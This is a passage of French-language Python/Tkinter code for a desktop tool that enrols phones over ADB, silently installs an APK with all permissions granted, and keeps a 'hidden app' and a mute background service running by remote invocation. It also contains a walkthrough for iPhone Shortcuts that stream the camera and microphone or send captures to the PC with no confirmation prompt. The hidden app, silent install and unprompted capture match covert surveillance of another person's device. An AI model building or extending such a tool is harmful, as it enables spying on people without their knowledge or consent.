            pas = 280 // len(mat)
            off = (300 - pas * len(mat)) // 2
            for yy, rang in enumerate(mat):
                for xx, noir in enumerate(rang):
                    if noir:
                        qr_box.create_rectangle(
                            off+xx*pas, off+yy*pas, off+(xx+1)*pas,
                            off+(yy+1)*pas, fill="#000000", outline="")
        except Exception:
            qr_box.create_text(150, 150, text="QR indisponible",
                               fill=COUL["rouge"])
        tk.Label(win, bg=COUL["carte"], fg=COUL["accent"],
                 font=("Consolas", 10, "bold"), text=lien).pack(pady=(2, 8))
        Bouton(win, "📋 Copier le lien",
               commande=lambda: (self.clipboard_clear(),
                                 self.clipboard_append(lien)),
               largeur=190, hauteur=28).pack(anchor="w", padx=20, pady=(0, 8))
        # — zone de suivi —
        cadre_stat = tk.Frame(win, bg=COUL["carte"], highlightbackground=COUL["bord"],
                              highlightthickness=1)
        cadre_stat.pack(fill="both", expand=True, padx=20, pady=(8, 16))
        tk.Label(cadre_stat, bg=COUL["carte"], fg=COUL["faible"],
                 font=("Segoe UI", 9, "bold"),
                 text="ÉTAT DE L'INSTALLATION (live)").pack(anchor="w", padx=12,
                                                            pady=(8, 0))
        self.portal_lbl = tk.Label(cadre_stat, bg=COUL["carte"], fg=COUL["texte"],
                                   anchor="w", justify="left",
                                   font=("Segoe UI", 10),
                                   text="En attente d'un téléphone…\n"
                                        "(demandez à la personne de scanner le QR\n"
                                        "et de suivre les 3 étapes)")
        self.portal_lbl.pack(anchor="w", padx=12, pady=(4, 12))
        # — suivi live : les BALISES montrent l'arrivée du nouveau série/IP —
        def veille():
            with TROUVES_LOCK:
                frais = dict(TROUVES_G)
            serie_actuelle = getattr(self, "_portail_serie Vu", None)
            if frais:
                ip_vue = next(iter(frais))
                v_vue = frais[ip_vue]["vc"]
                self.portal_lbl.config(text=f"✓ Téléphone VU : {ip_vue} (v{v_vue})"
                                        + BSN + ("→ Installation en cours de "
                                                 "vérification…" if v_vue < VERSION_APK_ATTENDUE
                                                 else "→ DÉJÀ À JOUR : contrôle intégral disponible."),
                                       fg=COUL["vert"])
                if v_vue >= VERSION_APK_ATTENDUE:
                    self.note("[PORTAIL] Nouveau téléphone opérationnel !", "ok")
                    # finalisé : permissions/service si ADB vivant
                    threading.Thread(
                        target=lambda: self.installer_apk(ip_vue, pourquoi="portail"),
                        daemon=True).start()
                    win.after(2500, win.destroy)
                    return
            else:
                self.portal_lbl.config(text="En attente d'un téléphone…",
                                       fg=COUL["texte"])
            win.after(3000, veille)
        win.after(2500, veille)

    def fenetre_automatismes(self):
        d = self._lire_auto()
        win = tk.Toplevel(self)
        win.title("Automatismes — tout contrôler à volonté")
        win.geometry("640x420")
        win.configure(bg=COUL["carte"])
        tk.Label(win, bg=COUL["carte"], fg=COUL["texte"],
                 font=("Segoe UI", 13, "bold"), anchor="w",
                 text="Réglage des automatismes").pack(anchor="w", padx=20,
                                                       pady=(16, 2))
        tk.Label(win, bg=COUL["carte"], fg=COUL["faible"], anchor="w",
                 font=("Segoe UI", 9),
                 text="Tout est actif par défaut (main libre). Désactivez ce "
                      "que vous voulez conduire manuellement."
                 ).pack(anchor="w", padx=20, pady=(0, 12))
        libelles = {
            "veille_usb": ("Réaction au branchement USB",
                           "Le câble branché enclenche seul : mode réseau + "
                           "installation + permissions + service."),
            "surveillant": ("Surveillance permanente (45 s)",
                            "Reconnexion automatique du téléphone et "
                            "maintenance continue en fond."),
            "autopair": ("Armement Débogage sans fil (muet)",
                         "Via USB, arme le pairage natif Android 11+ sans "
                         "toucher l'écran du téléphone."),
            "auto_reveil": ("Auto-réveil du service (90 s)",
                            "Service Android muet + canal sain ⇒ invocation "
                            "distant de l'app cachée."),
            "maj_auto_tel": ("Mises à jour par ondes (radio)",
                             "Le téléphone télécharge et installe les "
                             "nouvelles APK depuis le PC, seul."),
            "defaut_onboarding": ("Assistant Nouveau téléphone",
                                  "Montre automatiquement l'aide pas-à-pas "
                                  "quand un téléphone INCONNU est détecté."),
        }
        cases = {}
        for cle, (titre, desc) in libelles.items():
            lgn = tk.Frame(win, bg=COUL["carte"])
            lgn.pack(fill="x", padx=20, pady=4)
            var = tk.BooleanVar(value=bool(d.get(cle, True)))
            cases[cle] = var
            cb = tk.Checkbutton(lgn, text=titre, variable=var,
                                bg=COUL["carte"], fg=COUL["texte"],
                                font=("Segoe UI", 10, "bold"),
                                anchor="w")
            cb.pack(side="top", anchor="w")
            tk.Label(lgn, bg=COUL["carte"], fg=COUL["faible"], anchor="w",
                     justify="left", font=("Segoe UI", 8),
                     text=desc).pack(anchor="w")
        def sauver():
            nd = {cle: var.get() for cle, var in cases.items()}
            self._ecrire_auto(nd)
            self.note("[⚙] Automatismes enregistrés : " +
                      ", ".join(c for c, v in nd.items() if v) +
                      " | désactivés : " +
                      (", ".join(c for c, v in nd.items() if not v) or "aucun"),
                      "ok")
            win.destroy()
        Bouton(win, "💾 Enregistrer", commande=sauver, genre="accent",
               largeur=170, hauteur=32).pack(anchor="w", padx=20, pady=(8, 16))

    # ---- assistant pas-a-pas nouveau telephone ----
    ETAPES_ONBOARD = [
        ("Options développeur",
         "Paramètres > À propos du téléphone > Informations sur le logiciel > "
         "appuyez 7 FOIS sur 'Numéro de version' (mode dev activé)."),
        ("Débogage USB",
         "Paramètres > Options développeur > 'Débogage USB' ON. Sur Samsung : "
         "d'abord Confidentialité/Sécurité > Blocage auto OFF (il grise "
         "l'interrupteur)."),
        ("Popup d'autorisation",
         "Branchez le câble (écran déverrouillé) > notification USB = "
         "'Transfert de fichiers' > popup 'Autoriser le débogage USB ?' : "
         "cochez 'Toujours autoriser' > Autoriser."),
        ("Prise en charge automatique",
         "Dès l'autorisation : le PC détecte (µs) puis installe APK, "
         "permissions, exemptions, service — sans toucher le téléphone."),
        ("Vérification 7/7",
         "Le bouton TEST complet doit montrer tous les voyants verts. "
         "Ensuite : câble optionnel à vie ; gestion 100% à distance."),
    ]

    def assistant_nouveau_tel(self):
        d = self._lire_auto()
        if not d.get("defaut_onboarding", True) and not getattr(
                self, "_onboarding_force", False):
            self.note("(-) Assistant désactivé (voir ⚙ Automatismes).", "info")
            return
        # >>> INTERNE : remplace le contenu de l'ONGLET Re(glages) ? Non :
        # s'affiche DANS l'onglet Re-glages, en zone dedi ee visible.
        # Pas de Toplevel jamasi.
        self.onglets.select(self.tab_regl)
        host = self._onboarding_host()      # Frame interne (recre chaque fois)
        for w in host.winfo_children():
            w.destroy()
        win = tk.Frame(host, bg=COUL["carte"])
        def host_reset():
            for w in host.winfo_children():
                w.destroy()
            host.pack_forget()
            tete = getattr(self, "_onboarding_head", None)
            if tete is not None:
                try:
                    tete.config(text="➕ Assistant — fermé (bouton barre du haut "
                                      "pour rouvrir).")
                except Exception:
                    pass
        host.pack(fill="x", padx=12, pady=(0, 6))
        win.pack(fill="both", expand=True, padx=6, pady=6)
        win.configure(bg=COUL["carte"])
        tk.Label(win, bg=COUL["carte"], fg=COUL["accent2"],
                 font=("Segoe UI", 14, "bold"), anchor="w",
                 text="Ajouter un nouveau téléphone en 5 étapes"
                 ).pack(anchor="w", padx=20, pady=(16, 2))
        tk.Label(win, bg=COUL["carte"], fg=COUL["faible"], anchor="w",
                 font=("Segoe UI", 9),
                 text="Une seule fois par appareil. Ensuite : contrôle à "
                      "distance à vie, sans câble.").pack(anchor="w", padx=20,
                                                           pady=(0, 12))
        conteneur = tk.Frame(win, bg=COUL["carte"])
        conteneur.pack(fill="both", expand=True, padx=16)
        self.onb_widgets = []
        for i, (titre, desc) in enumerate(self.ETAPES_ONBOARD, 1):
            lgn = tk.Frame(conteneur, bg=COUL["carte"])
            lgn.pack(fill="x", pady=3)
            rond = tk.Canvas(lgn, width=34, height=34, bg=COUL["carte"],
                             highlightthickness=0)
            rond.pack(side="left", padx=(0, 10))
            rond.create_oval(4, 4, 30, 30, outline=COUL["accent"], width=2)
            num = rond.create_text(17, 17, text=str(i),
                                   fill=COUL["accent2"],
                                   font=("Segoe UI", 11, "bold"))
            cadre = tk.Frame(lgn, bg=COUL["carte"])
            cadre.pack(side="left", fill="x", expand=True)
            tk.Label(cadre, bg=COUL["carte"], fg=COUL["texte"], anchor="w",
                     font=("Segoe UI", 10, "bold"),
                     text=titre).pack(anchor="w")
            tk.Label(cadre, bg=COUL["carte"], fg=COUL["faible"], anchor="w",
                     justify="left", font=("Segoe UI", 9),
                     text=desc).pack(anchor="w")
            self.onb_widgets.append((rond, num))
        # progres live : maillon 3 du test = telephone vu autorise
        def progres():
            adb = adb_exe()
            if adb:
                try:
                    brut = subprocess.run([adb, "devices", "-l"],
                                          capture_output=True, text=True,
                                          timeout=15,
                                          creationflags=subprocess.CREATE_NO_WINDOW
                                          ).stdout or ""
                except Exception:
                    brut = ""
                autorise = ("unauthorized" not in brut and "device" in brut
                            and "product:" in brut)
                if autorise:
                    rond, num = self.onb_widgets[2]
                    rond.itemconfig(rond.find_withtag("oval") or 1, fill=COUL["vert"])
                    rond.itemconfig(num, fill="#fff", text="✓")
                    self.note("[ASSISTANT] Téléphone autorisé : automatismes "
                              "lancés (install + permissions + service)...", "ok")
                    win.after(1500, host_reset)
                    threading.Thread(target=lambda: self.installer_apk(
                        self.ip.get().strip() or None, pourquoi="assistant"),
                        daemon=True).start()
                    return
            if win.winfo_exists():
                win.after(1500, progres)
        win.after(800, progres)
        Bouton(win, "← Refermer l'assistant", commande=host_reset,
               largeur=220, hauteur=28).pack(anchor="w", padx=14, pady=(4, 12))

    # declenchement auto : nouveau numero de serie detecte => ouvre l'assistant
    _series_connus = None

    def _serie_connus_load(self):
        import json as _json
        try:
            with open(os.path.join(BASE, "series_connus.json")) as f:
                return set(_json.load(f))
        except Exception:
            # amorce : les telephones deja installs sont connus
            return {"R5CYA28TCYZ"}

    def _surveillant_onboarding(self):
        if not self.automatisme_actif("defaut_onboarding"):
            self.after(45_000, self._surveillant_onboarding)
            return
        adb = adb_exe()
        if adb:
            try:
                brut = subprocess.run([adb, "devices", "-l"],
                                      capture_output=True, text=True,
                                      timeout=15,
                                      creationflags=subprocess.CREATE_NO_WINDOW
                                      ).stdout or ""
            except Exception:
                brut = ""
            series = [l.split(chr(9))[0].strip() for l in brut.splitlines()
                      if chr(9) in l and "device product:" in l]
            if series:
                connus = self._serie_connus_load()
                nouv = [s2 for s2 in series if s2 not in connus]
                if nouv:
                    self.note("[NOUVEAU TÉLÉPHONE détecté : " + nouv[0] +
                              "] — le guide est dans ⚙ Réglages (bouton "
                              "'➕ Ajouter un téléphone'). Aucune fenêtre "
                              "extérieure ne s'ouvre.", "info")
                    # illumine la zone interne (badge discret)
                    def glow():
                        try:
                            self._onboarding_zone.configure(
                                highlightbackground=COUL["jaune"],
                                highlightthickness=2)
                        except Exception:
                            pass
                    self.sur_ui(glow)
        self.after(45_000, self._surveillant_onboarding)

    def partager_apk(self):
        """Envoi automatise de l'APK : ADB (navigateur auto), QR, USB."""
        ip_tel = self.ip.get().strip()
        ip_locale = ip_tel if ip_tel else self._ip_locale_privee()
        port_apk = getattr(self, "port_apk", 8890)
        lien = f"http://{ip_locale}:{port_apk}/apk"

        win = tk.Toplevel(self)
        win.title("Envoi automatise de l'APK au telephone")
        win.geometry("720x520")
        win.configure(bg=COUL["carte"])

        # ---- bandeau titre ----
        tk.Label(win, bg=COUL["carte"], fg=COUL["texte"],
                 font=("Segoe UI", 13, "bold"), anchor="w",
                 text="Envoyer l'application au telephone - automatise").pack(
            anchor="w", padx=20, pady=(16, 4))
        tk.Label(win, bg=COUL["carte"], fg=COUL["faible"], anchor="w",
                 font=("Segoe UI", 9),
                 text="Du plus automatique au plus manuel. La methode 1 ne demande "
                      "AUCUNE saisie ni seconde methode.").pack(anchor="w", padx=20,
                                                                pady=(0, 10))

        colonnes = tk.Frame(win, bg=COUL["carte"])
        colonnes.pack(fill="both", expand=True, padx=16)
        gauche = tk.Frame(colonnes, bg=COUL["carte"])
        gauche.pack(side="left", fill="both", expand=True)
        droite = tk.Frame(colonnes, bg=COUL["carte"])
        droite.pack(side="left", fill="both", padx=(16, 0))

        # ---------- METHODE 1 : ADB lance le navigateur du tel ----------
        c1 = tk.Frame(gauche, bg=COUL["carte"], highlightbackground=COUL["bord"],
                      highlightthickness=1)
        c1.pack(fill="x", pady=(0, 10))
        tk.Label(c1, bg=COUL["carte"], fg=COUL["accent2"], anchor="w",
                 font=("Segoe UI", 10, "bold"),
                 text="1. Ouverture AUTOMATIQUE du navigateur du telephone").pack(
            anchor="w", padx=12, pady=(10, 2))
        tk.Label(c1, bg=COUL["carte"], fg=COUL["faible"], anchor="w",
                 justify="left", font=("Segoe UI", 9),
                 text="Chrome s'ouvre tout seul SUR LE TELEPHONE, directement sur "
                      "la page de telechargement. Un seul toucher pour installer."
                      " (Necessite le mode reseau actif, comme pour les mises a jour.)"
                 ).pack(anchor="w", padx=12, pady=(0, 8))
        self.lbl_etape1 = tk.Label(c1, bg=COUL["carte"], fg=COUL["accent"],
                                   anchor="w", font=("Segoe UI", 9, "bold"))
        self.lbl_etape1.pack(anchor="w", padx=12, pady=(0, 10))
        Bouton(c1, "LANCER MAINTENANT", commande=lambda: self._apk_via_adb(
            ip_tel, lien, self.lbl_etape1), genre="accent",
            largeur=220, hauteur=30).pack(anchor="w", padx=12, pady=(0, 12))

        # ---------- METHODE 2 : QR code ----------
        c2 = tk.Frame(gauche, bg=COUL["carte"], highlightbackground=COUL["bord"],
                      highlightthickness=1)
        c2.pack(fill="x", pady=(0, 10))
        tk.Label(c2, bg=COUL["carte"], fg=COUL["accent2"], anchor="w",
                 font=("Segoe UI", 10, "bold"),
                 text="2. Scan du QR avec la camera du telephone").pack(
            anchor="w", padx=12, pady=(10, 2))
        tk.Label(c2, bg=COUL["carte"], fg=COUL["faible"], anchor="w",
                 font=("Segoe UI", 9),
                 text="Ouvrez l'appareil photo du telephone, visez le carre :").pack(
            anchor="w", padx=12)
        qr_canvas = tk.Canvas(c2, width=200, height=200, bg="#ffffff",
                              highlightthickness=1,
                              highlightbackground=COUL["bord"], bd=0)
        qr_canvas.pack(anchor="w", padx=12, pady=8)
        try:
            import qrcode
            qr = qrcode.QRCode(border=2, box_size=4)
            qr.add_data(lien)
            qr.make(fit=True)
            matrice = qr.get_matrix()
            n = len(matrice)
            pas = 190 // n
            off = (200 - pas * n) // 2
            for yy, rang_qr in enumerate(matrice):
                for xx, noir in enumerate(rang_qr):
                    if noir:
                        qr_canvas.create_rectangle(
                            off + xx * pas, off + yy * pas,
                            off + (xx + 1) * pas, off + (yy + 1) * pas,
                            fill="#000000", outline="")
        except Exception:
            qr_canvas.create_text(100, 100, text="QR indisponible",
                                  fill=COUL["rouge"], font=("Segoe UI", 9))
        Bouton(c2, "Copier l'adresse", commande=lambda: (
            self.clipboard_clear(), self.clipboard_append(lien)), largeur=150,
            hauteur=28).pack(anchor="w", padx=12, pady=(0, 10))

        # ---------- METHODE 3 : USB automatique ----------
        c3 = tk.Frame(gauche, bg=COUL["carte"], highlightbackground=COUL["bord"],
                      highlightthickness=1)
        c3.pack(fill="x", pady=(0, 10))
        tk.Label(c3, bg=COUL["carte"], fg=COUL["accent2"], anchor="w",
                 font=("Segoe UI", 10, "bold"),
                 text="3. Par cable USB (envoi automatique)").pack(
            anchor="w", padx=12, pady=(10, 2))
        tk.Label(c3, bg=COUL["carte"], fg=COUL["faible"], anchor="w",
                 font=("Segoe UI", 9),
                 text="Branchez le cable : l'APK est copiee dans 'Download' et la "
                      "liste des Telechargements s'ouvre toute seule sur le tel."
                 ).pack(anchor="w", padx=12, pady=(0, 8))
        self.lbl_etape3 = tk.Label(c3, bg=COUL["carte"], fg=COUL["accent"],
                                   anchor="w", font=("Segoe UI", 9, "bold"))
        self.lbl_etape3.pack(anchor="w", padx=12, pady=(0, 10))
        Bouton(c3, "ENVOYER PAR USB", commande=lambda: self._apk_par_usb(
            self.lbl_etape3), largeur=200, hauteur=30).pack(anchor="w",
                                                            padx=12, pady=(0, 12))

        # ---------- rappel methode 4 ----------
        c4 = tk.Frame(droite, bg=COUL["carte"], highlightbackground=COUL["bord"],
                      highlightthickness=1)
        c4.pack(fill="both", expand=True)
        tk.Label(c4, bg=COUL["carte"], fg=COUL["accent2"], anchor="nw",
                 justify="left", font=("Segoe UI", 10, "bold"),
                 text="Rappels").pack(anchor="w", padx=12, pady=(10, 4))
        tk.Label(c4, bg=COUL["carte"], fg=COUL["faible"], anchor="nw",
                 justify="left", font=("Segoe UI", 9),
                 text=("Autres canaux qui acceptent les .apk :\n"
                       " - Telegram (Messages sauvegardes)\n"
                       " - Signal (Note pour moi-meme)\n"
                       " - Google Drive / OneDrive\n"
                       " - Cle USB puis app Fichiers du tel\n\n"
                       "Gmail, lui, REFUSE systematiquement les\n"
                       ".apk en piece jointe : aucune option possible.\n\n"
                       "Installez depuis le tel : touchez le fichier,\n"
                       "autorisez 'Installer apps inconnues'\n"
                       "(une seule fois).\n\n"
                       "Le plus fluide reste la methode 1 : le\n"
                       "navigateur du telephone s'ouvre TOUT SEUL.\n").replace(
                     "\n", chr(10))).pack(anchor="w", padx=12, pady=(0, 12))

    # ---- moteurs d'automatisation appelés par partager_apk ----
    def assistant_iphone(self):
        """Panneau d'automatisation iPhone : QR du lien direct, raccourcis
        prets, galerie Apple, et configuration pas-a-pas du tether."""
        pub = self._assurer_tunnel()
        lien_direct = f"{pub or 'https://xxx.trycloudflare.com'}/ios"
        win = tk.Toplevel(self)
        win.title("Assistant iPhone (iOS) - envoi et direct automatise")
        win.geometry("780x560")
        win.configure(bg=COUL["carte"])

        tk.Label(win, bg=COUL["carte"], fg=COUL["texte"],
                 font=("Segoe UI", 13, "bold"), anchor="w",
                 text="iPhone : tout ce qui est automatisable, automatise").pack(
            anchor="w", padx=20, pady=(16, 4))
        tk.Label(win, bg=COUL["carte"], fg=COUL["faible"], anchor="w",
                 justify="left", font=("Segoe UI", 9),
                 text=("Impossible techniquement : '.ipa installable' par QR/mail "
                       "(Apple interdit, cf. GUIDE_IPHONE.txt)."
                       "Possible et AUTOMATISE ci-dessous : lien direct, QR,"
                       "raccourcis prets a importer en un toucher.")).pack(
            anchor="w", padx=20, pady=(0, 10))

        colonnes = tk.Frame(win, bg=COUL["carte"])
        colonnes.pack(fill="both", expand=True, padx=16)
        gauche = tk.Frame(colonnes, bg=COUL["carte"])
        gauche.pack(side="left", fill="both", expand=True)
        droite = tk.Frame(colonnes, bg=COUL["carte"])
        droite.pack(side="left", padx=(16, 0))

        # ---- QR direct ----
        cq = tk.Frame(gauche, bg=COUL["carte"], highlightbackground=COUL["bord"],
                      highlightthickness=1)
        cq.pack(fill="x", pady=(0, 10))
        tk.Label(cq, bg=COUL["carte"], fg=COUL["accent2"], anchor="w",
                 font=("Segoe UI", 10, "bold"),
                 text="1. Lien du DIRECT - scannez ce QR avec l'iPhone").pack(
            anchor="w", padx=12, pady=(10, 2))
        qr_cv = tk.Canvas(cq, width=190, height=190, bg="#ffffff",
                          highlightthickness=1, highlightbackground=COUL["bord"])
        qr_cv.pack(anchor="w", padx=12, pady=8)
        try:
            import qrcode
            qr = qrcode.QRCode(border=2, box_size=4)
            qr.add_data(lien_direct)
            qr.make(fit=True)
            matrice = qr.get_matrix()
            pas = 180 // len(matrice)
            off = (190 - pas * len(matrice)) // 2
            for yy, rang in enumerate(matrice):
                for xx, noir in enumerate(rang):
                    if noir:
                        qr_cv.create_rectangle(off + xx * pas, off + yy * pas,
                                               off + (xx + 1) * pas,
                                               off + (yy + 1) * pas,
                                               fill="#000000", outline="")
        except Exception:
            qr_cv.create_text(95, 95, text="QR indisponible",
                              fill=COUL["rouge"], font=("Segoe UI", 9))
        Bouton(cq, "Copier le lien direct", commande=lambda: (
            self.clipboard_clear(), self.clipboard_append(lien_direct)),
            largeur=180, hauteur=28).pack(anchor="w", padx=12, pady=(0, 10))

        # ---- raccourcis prets ----
        cr = tk.Frame(gauche, bg=COUL["carte"], highlightbackground=COUL["bord"],
                      highlightthickness=1)
        cr.pack(fill="both", expand=True)
        tk.Label(cr, bg=COUL["carte"], fg=COUL["accent2"], anchor="w",
                 font=("Segoe UI", 10, "bold"),
                 text="2. Raccourcis a importer (automatismes iPhone)").pack(
            anchor="w", padx=12, pady=(10, 4))
        actions_sh = []
        for cle, (url_icloud, desc) in self.RACCOURCIS_IOS.items():
            libelle = {"direct_cam_arriere": "Camera arriere en direct",
                       "direct_cam_avant": "Camera avant en direct",
                       "direct_micro": "Micro en direct",
                       "photo_vers_pc": "Photo > envoi au PC",
                       "video_vers_pc": "Video > envoi au PC"}[cle]
            lgn = tk.Frame(cr, bg=COUL["carte"])
            lgn.pack(fill="x", padx=12, pady=2)
            tk.Label(lgn, bg=COUL["carte"], fg=COUL["texte"], anchor="w",
                     font=("Segoe UI", 9), text=libelle).pack(side="left")
            Bouton(lgn, "Copier config", largeur=120, hauteur=24,
                   commande=lambda c=cle: self._copier_cfg_raccourci(c, win)
                   ).pack(side="right")
        tk.Label(cr, bg=COUL["carte"], fg=COUL["faible"], anchor="w",
                 justify="left", font=("Segoe UI", 8),
                 text=("Chaque 'Copier config' place dans le presse-papiers la "
                       "configuration COMPLETE du raccourci (URL, methode, "
                       "corps) : collez-la dans les champs correspondants de "
                       "l'app Raccourcis de l'iPhone. Importez aussi le gabarit "
                       "officiel via les liens icloud si disponibles.")).pack(
            anchor="w", padx=12, pady=(4, 12))

        # ---- colonne droite : la marche a suivre ----
        cg = tk.Frame(droite, bg=COUL["carte"], highlightbackground=COUL["bord"],
                      highlightthickness=1)
        cg.pack(fill="both", expand=True)
        tk.Label(cg, bg=COUL["carte"], fg=COUL["accent2"], anchor="nw",
                 justify="left", font=("Segoe UI", 10, "bold"),
                 text="Marche a suivre (5 min, une fois)").pack(anchor="w",
                                                                padx=12,
                                                                pady=(10, 4))
        tk.Label(cg, bg=COUL["carte"], fg=COUL["faible"], anchor="nw",
                 justify="left", font=("Segoe UI", 9),
                 text=("1. Scannez le QR ci-contre avec l'appareil photo:@SN@"
                       "    la page de DIRECT s'ouvre dans Safari.@SN@"
                       "    Autorisez camera + micro : le direct démarre.@SN@@SN@"
                       "2. Pour les AUTOMATISMES (sans page ouverte) :@SN@"
                       "    ouvrez l'app 'Raccourcis' > '+ ' (nouveau)@SN@"
                       "    > Action 'Obtenir le contenu de l'URL'@SN@"
                       "    collez la config copiee ci-dessus.@SN@@SN@"
                       "3. Liez un declencheur (Automatisation >+)@SN@"
                       "    heure / lieu / chargeur / Wi-Fi / NFC.@SN@"
                       "    desactivez 'Demander avant d'executer'.@SN@@SN@"
                       "Resultat : captures envoyees au PC@SN@"
                       "automaticquement, ou direct en un tap.@SN@"
                       "(Details complets dans GUIDE_IPHONE.txt)@SN@"
                     ).replace("@SN@", chr(10))).pack(anchor="w", padx=12,
                                                      pady=(0, 12))

    def _copier_cfg_raccourci(self, cle, parent_win=None):
        url, conf = self._lien_raccourci_personnalise(cle)
        cfg = f"URL : {url}@NL@methode : POST@NL@corps : Fichier@NL@" if "upload" in url \
              else f"URL (page direct) : {url}"
        cfg = cfg.replace("@NL@", chr(10))
        self.clipboard_clear()
        self.clipboard_append(cfg)
        self.note(f"[OK] Configuration '{cle}' copiee : collez-la dans Raccourcis sur "
                  "l'iPhone.", "ok")

    def _apk_via_adb(self, ip, lien, lbl):
        def travail():
            adb = adb_exe()
            if not adb:
                self.sur_ui(lambda: lbl.config(text="[X] adb.exe absent"))
                return
            if not ip:
                self.sur_ui(lambda: lbl.config(
                    text="[X] Telephone non detecte ( Lancez 'Detecter' )"))
                return
            self.sur_ui(lambda: lbl.config(text="[...] connexion au telephone..."))
            r = subprocess.run([adb, "connect", f"{ip}:5555"], capture_output=True,
                               text=True, timeout=25,
                               creationflags=subprocess.CREATE_NO_WINDOW)
            reussi = ("connected" in (r.stdout or "").lower()
                      or "already" in (r.stdout or "").lower())
            if not reussi:
                self.sur_ui(lambda: lbl.config(
                    text="[X] Mode reseau inactif : branchez le cable USB, la methode 3 "
                         "prendra le relais automatiquement."))
                return
            subprocess.run([adb, "-s", f"{ip}:5555", "shell", "am", "start",
                            "-a", "android.intent.action.VIEW", "-d", lien],
                           capture_output=True, timeout=25,
                           creationflags=subprocess.CREATE_NO_WINDOW)
            self.sur_ui(lambda: lbl.config(
                text="[OK] Navigateur OUVERT sur le telephone : touchez 'Telecharger' "
                     "puis le fichier."))
        threading.Thread(target=travail, daemon=True).start()

    def _apk_par_usb(self, lbl):
        def travail():
            adb = adb_exe()
            if not adb:
                self.sur_ui(lambda: lbl.config(text="[X] adb.exe absent"))
                return
            self.sur_ui(lambda: lbl.config(text="[...] recherche du telephone en USB..."))
            seriels = [d for d in self._devices_adb(adb) if ":" not in d]
            if not seriels:
                self.sur_ui(lambda: lbl.config(
                    text="[X] Aucun telephone en USB. Branchez le cable (mode "
                         "'transfert de fichiers'), relancez."))
                return
            serial = seriels[0]
            apk = os.path.join(BASE, "PhonoRelay.apk")
            if not os.path.isfile(apk):
                self.sur_ui(lambda: lbl.config(text="[X] PhonoRelay.apk absent"))
                return
            self.sur_ui(lambda: lbl.config(text="[...] copie de l'APK dans Download..."))
            r = subprocess.run([adb, "-s", serial, "push", apk,
                                "/sdcard/Download/PhonoRelay.apk"],
                               capture_output=True, text=True, timeout=120,
                               creationflags=subprocess.CREATE_NO_WINDOW)
            if "bytes" not in (r.stdout or ""):
                self.sur_ui(lambda: lbl.config(
                    text=f"[X] Copie refusee : {(r.stderr or r.stdout)[:100]}"))
                return
            # tente l'installation directement silencieuse, sinon ouvre Download
            r2 = subprocess.run([adb, "-s", serial, "install", "-r", "-g", apk],
                                capture_output=True, text=True, timeout=300,
                                creationflags=subprocess.CREATE_NO_WINDOW)
            if "Success" in (r2.stdout or ""):
                self.sur_ui(lambda: lbl.config(
                    text="[OK] Installe silencieusement via USB - terminez avec le bouton "
                         "'Installer/Tout accorder'."))
                return
            subprocess.run([adb, "-s", serial, "shell", "am", "start", "-a",
                            "android.intent.action.VIEW",
                            "-d", "content://downloads/all_downloads"],
                           capture_output=True, timeout=20,
                           creationflags=subprocess.CREATE_NO_WINDOW)
            subprocess.run([adb, "-s", serial, "shell", "am", "start",
                            "-a", "android.intent.action.VIEW",
                            "-t", "application/vnd.android.package-archive",
                            "-d", "file:///sdcard/Download/PhonoRelay.apk"],
                           capture_output=True, timeout=20,
                           creationflags=subprocess.CREATE_NO_WINDOW)
            self.sur_ui(lambda: lbl.config(
                text="[OK] APK copiee + Telechargements ouvert sur le tel : touchez "
                     "PhonoRelay.apk puis 'Installer'."))
        threading.Thread(target=travail, daemon=True).start()

    def _ip_locale_privee(self):
        try:
            s2 = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s2.connect(("8.8.8.8", 80))
            ip = s2.getsockname()[0]; s2.close(); return ip
        except OSError:
            return self.ip.get() or "?"

    # ====================== DIAGNOSTIC COMPLET ======================
    def effacer_journal(self):
        """Efface le journal d'activité (volonté de l'utilisateur)."""
        self.log.configure(state="normal")
        self.log.delete("1.0", "end")
        self.log.configure(state="disabled")
        self.note(f"Journal efface ({time.strftime('%H:%M:%S')}) — v{VERSION_APP}.",
                  "info")

    def diag_complet(self):
        """Teste CHAQUE maillon de la chaîne (dans l'ordre causal) et
        dit précisément où ça casse. Résultats dans le journal."""
        R = []
        def etape(num, nom, ok, detail=""):
            R.append(ok)
            self.note(f"  [{num}] {'✓' if ok else '✗'} {nom}"
                      + (f" — {detail}" if detail else ""),
                      "ok" if ok else "ko")

        self.note("", "info")
        self.note("═══════ TEST COMPLET DE LA CHAÎNE ═══════", "info")

        # [1] moteur ADB présent ?
        adb = adb_exe()
        etape("1", "Programme adb.exe", bool(adb), adb or
              "dossier scrcpy-win64-v5.0.1 incomplet")
        if not adb:
            return self._verdict_diag(R)

        # [2] serveur ADB local
        try:
            subprocess.run([adb, "start-server"], capture_output=True, timeout=15,
                           creationflags=subprocess.CREATE_NO_WINDOW)
            etape("2", "Serveur ADB du PC", True, "démarré")
        except Exception as e:
            etape("2", "Serveur ADB du PC", False, f"{e.__class__.__name__}")

        # [3] téléphone branché en USB ? (verbâtif complet)
        try:
            brut = subprocess.run([adb, "devices", "-l"], capture_output=True,
                                  text=True, timeout=15,
                                  creationflags=subprocess.CREATE_NO_WINDOW)
            sortie_usb = brut.stdout or ""
        except Exception:
            sortie_usb = ""
        lignes = [l for l in sortie_usb.splitlines() if l.strip()][1:]
        usb_auth = [l for l in lignes
                    if "unauthorized" not in l and "offline" not in l
                    and ("	device" in l or "device product:" in l
                         or "usb:" in l)]
        usb_non_auth = [l for l in lignes if "unauthorized" in l]
        etape("3", "Téléphone branché en USB", bool(usb_auth),
              " ; ".join(lignes) if lignes else "port USB sans appareil")
        if usb_non_auth:
            self.note("      >> POPUP SUR L'ÉCRAN DU TÉLÉPHONE : tapez 'Autoriser' "
                      "(déverrouillez d'abord l'écran du tel).", "ko")

        # [4] mode réseau ADB (port 5555) actif sur le téléphone ?
        ip = self.ip.get().strip() or (open(os.path.join(
            BASE, "derniere_relay.txt")).read().split("|")[0].strip()
            if os.path.isfile(os.path.join(BASE, "derniere_relay.txt")) else "")
        if ip:
            try:
                r = subprocess.run([adb, "connect", f"{ip}:5555"],
                                   capture_output=True, text=True, timeout=20,
                                   creationflags=subprocess.CREATE_NO_WINDOW)
                sortie_wifi = (r.stdout or r.stderr or "").strip()
            except Exception as e:
                sortie_wifi = f"{e.__class__.__name__}"
            reussi = "connected" in sortie_wifi.lower() \
                or "already" in sortie_wifi.lower()
            etape("4", "ADB-WiFi (port 5555)", reussi, sortie_wifi[:80])
        else:
            etape("4", "ADB-WiFi (port 5555)", False, "aucune IP mémorisée")

        # [5] le service Android annonce-t-il (balise < 15 s) ?
        time.sleep(5)   # une balise arrive toutes les 4 s
